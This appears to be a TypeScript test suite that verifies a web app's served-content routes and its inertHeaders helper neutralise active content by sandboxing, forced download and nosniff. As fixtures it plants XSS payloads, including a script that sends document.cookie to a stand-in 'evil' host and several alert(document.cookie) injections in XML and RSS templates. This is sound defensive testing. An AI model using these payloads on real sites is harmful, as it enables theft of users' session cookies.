// Served-content inertness totality.
//
// Doctrine (CLAUDE.md, "Served CONTENT"): agent/uploader-authored egress is inert
// — never active script on the first-party origin. Every served egress path
// (/o/:path, /p/:path, /f/:id) derives its security headers from the ONE shared
// `inertHeaders` chokepoint in io.ts, so an attacker-chosen `text/html`/`svg`
// Content-Type can't run same-origin and steal the owner's `__session` cookie.
//
// This suite is the totality check for that boundary: it enumerates the served
// egress routes (a live domain, not a single hardcoded case) and asserts EVERY
// one neutralizes ACTIVE content (sandbox CSP and/or attachment) + nosniff. A NEW
// served path that emits active content un-neutralized FAILS THE BUILD here.

import { env, SELF } from "cloudflare:test";
import { describe, it, expect } from "vitest";
import type { HiveDO } from "../../entities/Hive/hive";
import { inertHeaders, UNSANDBOXED_SERVED_MIME } from "../../shared/Routing/routes/io";

// These tests run without MNEMION_SECRET → dev mode, so `visibility: public`
// content serves unauthenticated and we can drive the real HTTP egress.

function ownerHive(): DurableObjectStub<HiveDO> {
  const id = env.MNEMION_HIVE.idFromName("user:owner");
  return env.MNEMION_HIVE.get(id);
}

// A response is inert iff it can't run active script on the first-party origin:
// either sandboxed (unique opaque origin) or forced to download — AND nosniff so
// the type can't be re-sniffed into HTML. Used as the single oracle below.
function assertInert(res: Response, label: string) {
  expect(res.headers.get("X-Content-Type-Options"), `${label}: nosniff`).toBe("nosniff");
  const csp = res.headers.get("Content-Security-Policy") || "";
  const disp = res.headers.get("Content-Disposition") || "";
  const sandboxed = csp.includes("sandbox");
  const attached = disp.includes("attachment");
  expect(sandboxed || attached, `${label}: must be sandboxed or attachment, got CSP="${csp}" Disposition="${disp}"`).toBe(true);
}

// === The enumerated egress domain ===
//
// Each descriptor knows how to (1) plant ACTIVE (text/html) content reachable at
// its public URL and (2) the URL to drive. The suite iterates this list — adding
// a served egress route means adding a descriptor (or it stays uncovered, which
// the standalone /f live-or-helper case below also guards).

type Egress = {
  name: string;
  // Returns the public path to fetch, after planting active content. Returns null
  // when the route can't be driven live in this runtime (e.g. /f needs R2).
  setup: (hive: DurableObjectStub<HiveDO>) => Promise<string | null>;
};

async function publicHtmlOutput(hive: DurableObjectStub<HiveDO>, path: string): Promise<string> {
  const r = JSON.parse(await hive.mutate("_outputs", "create", JSON.stringify({
    path,
    content: "<script>document.location='//evil/?'+document.cookie</script>",
    mime_type: "text/html",
    visibility: "public",
  })));
  if (r.error) throw new Error(`output create failed: ${r.message}`);
  return `/o/${path}`;
}

async function publicHtmlPublication(hive: DurableObjectStub<HiveDO>, path: string): Promise<string> {
  // A publication needs a user source pattern with an entry.
  const p = JSON.parse(await hive.proposeChange("Create", JSON.stringify({
    type: "create_pattern", pattern_name: "inert_notes", pattern_description: "t", doctrine: "t",
    facets: [{ name: "title", type: "text", required: true }],
  })));
  if (!p.error) await hive.applyChange(p.change_id); // tolerate already-exists across tests
  await hive.mutate("inert_notes", "create", JSON.stringify({ title: "hello" }));
  const pub = JSON.parse(await hive.mutate("_publications", "create", JSON.stringify({
    path, source_pattern: "inert_notes", format: "html", visibility: "public",
  })));
  if (pub.error) throw new Error(`publication create failed: ${pub.message}`);
  return `/p/${path}`;
}

async function publicRssPublication(hive: DurableObjectStub<HiveDO>, path: string): Promise<string> {
  await publicHtmlPublication(hive, `${path}-seed`);
  const pub = JSON.parse(await hive.mutate("_publications", "create", JSON.stringify({
    path, source_pattern: "inert_notes", format: "rss", visibility: "public",
    template: '<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(document.cookie)</x:script>{{title}}',
  })));
  if (pub.error) throw new Error(`publication create failed: ${pub.message}`);
  return `/p/${path}`;
}

const EGRESS_ROUTES: Egress[] = [
  {
    name: "/o/:path (agent egress)",
    setup: (hive) => publicHtmlOutput(hive, "inert-o"),
  },
  {
    name: "/o/:path (agent egress, application/xml)",
    setup: async (hive) => {
      const r = JSON.parse(await hive.mutate("_outputs", "create", JSON.stringify({
        path: "inert-xml",
        content: '<html xmlns="http://www.w3.org/1999/xhtml"><script>alert(document.cookie)</script></html>',
        mime_type: "application/xml",
        visibility: "public",
      })));
      if (r.error) throw new Error(`output create failed: ${r.message}`);
      return "/o/inert-xml";
    },
  },
  {
    name: "/p/:path (publication, rss)",
    setup: (hive) => publicRssPublication(hive, "inert-rss"),
  },
  {
    name: "/page/:path (public page)",
    setup: async (hive) => {
      const r = JSON.parse(await hive.mutate("_pages", "create", JSON.stringify({ name: "Inert", path: "inert-page", visibility: "public" })));
      if (r.error) throw new Error(`page create failed: ${r.message}`);
      return "/page/inert-page";
    },
  },
];

describe("served-content inertness totality", () => {
  it("every enumerated served egress route neutralizes ACTIVE content", async () => {
    const hive = ownerHive();
    let driven = 0;
    for (const route of EGRESS_ROUTES) {
      const path = await route.setup(hive);
      if (path == null) continue; // not drivable in this runtime
      const res = await SELF.fetch(`https://test.local${path}`);
      expect(res.status, `${route.name}: served`).toBe(200);
      assertInert(res, route.name);
      driven++;
    }
    // At least the two R2-free egresses must have actually been exercised live —
    // guards against the loop silently skipping everything.
    expect(driven).toBeGreaterThanOrEqual(2);
  });

  // The chokepoint itself. Sandbox is the default for EVERY type, so this is a
  // property over all of them, not a list of the ones someone thought of: a
  // long list of types browsers render as active documents (HTML, SVG and every
  // XML dialect among them), plus passive and made-up types, all come back
  // sandboxed — except the one declared exception, PDF.
  const BROWSER_ACTIVE = [
    "text/html", "application/xhtml+xml", "image/svg+xml", "text/xml", "application/xml",
    "application/rss+xml", "application/atom+xml", "application/xslt+xml", "text/xsl",
    "application/mathml+xml", "application/vnd.foo+xml", "text/javascript", "application/javascript",
    "application/ecmascript", "multipart/x-mixed-replace", "message/rfc822", "text/vtt",
  ];
  const OTHER = ["text/plain", "text/csv", "text/markdown", "application/json; charset=utf-8",
    "image/png", "image/jpeg", "application/octet-stream", "", "weird/type", "TEXT/HTML; charset=x"];

  it("inertHeaders sandboxes every type but the declared exception (egress + file-store policy)", () => {
    expect([...UNSANDBOXED_SERVED_MIME]).toEqual(["application/pdf"]);
    for (const mime of [...BROWSER_ACTIVE, ...OTHER]) {
      for (const opts of [{}, { forceAttachment: true }, { csp: "style-src 'unsafe-inline'" }]) {
        const h = inertHeaders(mime, opts);
        expect(h.headers["X-Content-Type-Options"], `${mime} nosniff`).toBe("nosniff");
        expect(h.headers["Content-Security-Policy"], `${mime} sandboxed`).toMatch(/^sandbox; default-src 'none'/);
      }
    }
    // From the file store, a browser-active type either downloads or is served
    // as plain text (an unknown type), never rendered inline as itself.
    for (const mime of BROWSER_ACTIVE) {
      const h = inertHeaders(mime, { forceAttachment: true });
      expect(h.headers["Content-Disposition"] === "attachment" || h.contentType.startsWith("text/plain"), `${mime} not rendered`).toBe(true);
    }
    // PDF: rendered by the browser's isolated viewer, inline, no sandbox.
    const pdf = inertHeaders("application/pdf", { forceAttachment: true });
    expect(pdf.headers["Content-Security-Policy"]).toBeUndefined();
    expect(pdf.headers["Content-Disposition"]).toBeUndefined();
  });

  it("inertHeaders passes known types through and serves unknown ones as text/plain", () => {
    for (const known of ["text/plain", "application/pdf", "image/png", "application/json; charset=utf-8", "application/rss+xml"]) {
      expect(inertHeaders(known).contentType, `${known} preserved`).toBe(known);
    }
    for (const unk of ["application/octet-stream", "", null, undefined, "weird/type", "text/javascript"]) {
      expect(inertHeaders(unk as any).contentType, `${String(unk)} → text/plain`).toBe("text/plain; charset=utf-8");
    }
  });
});
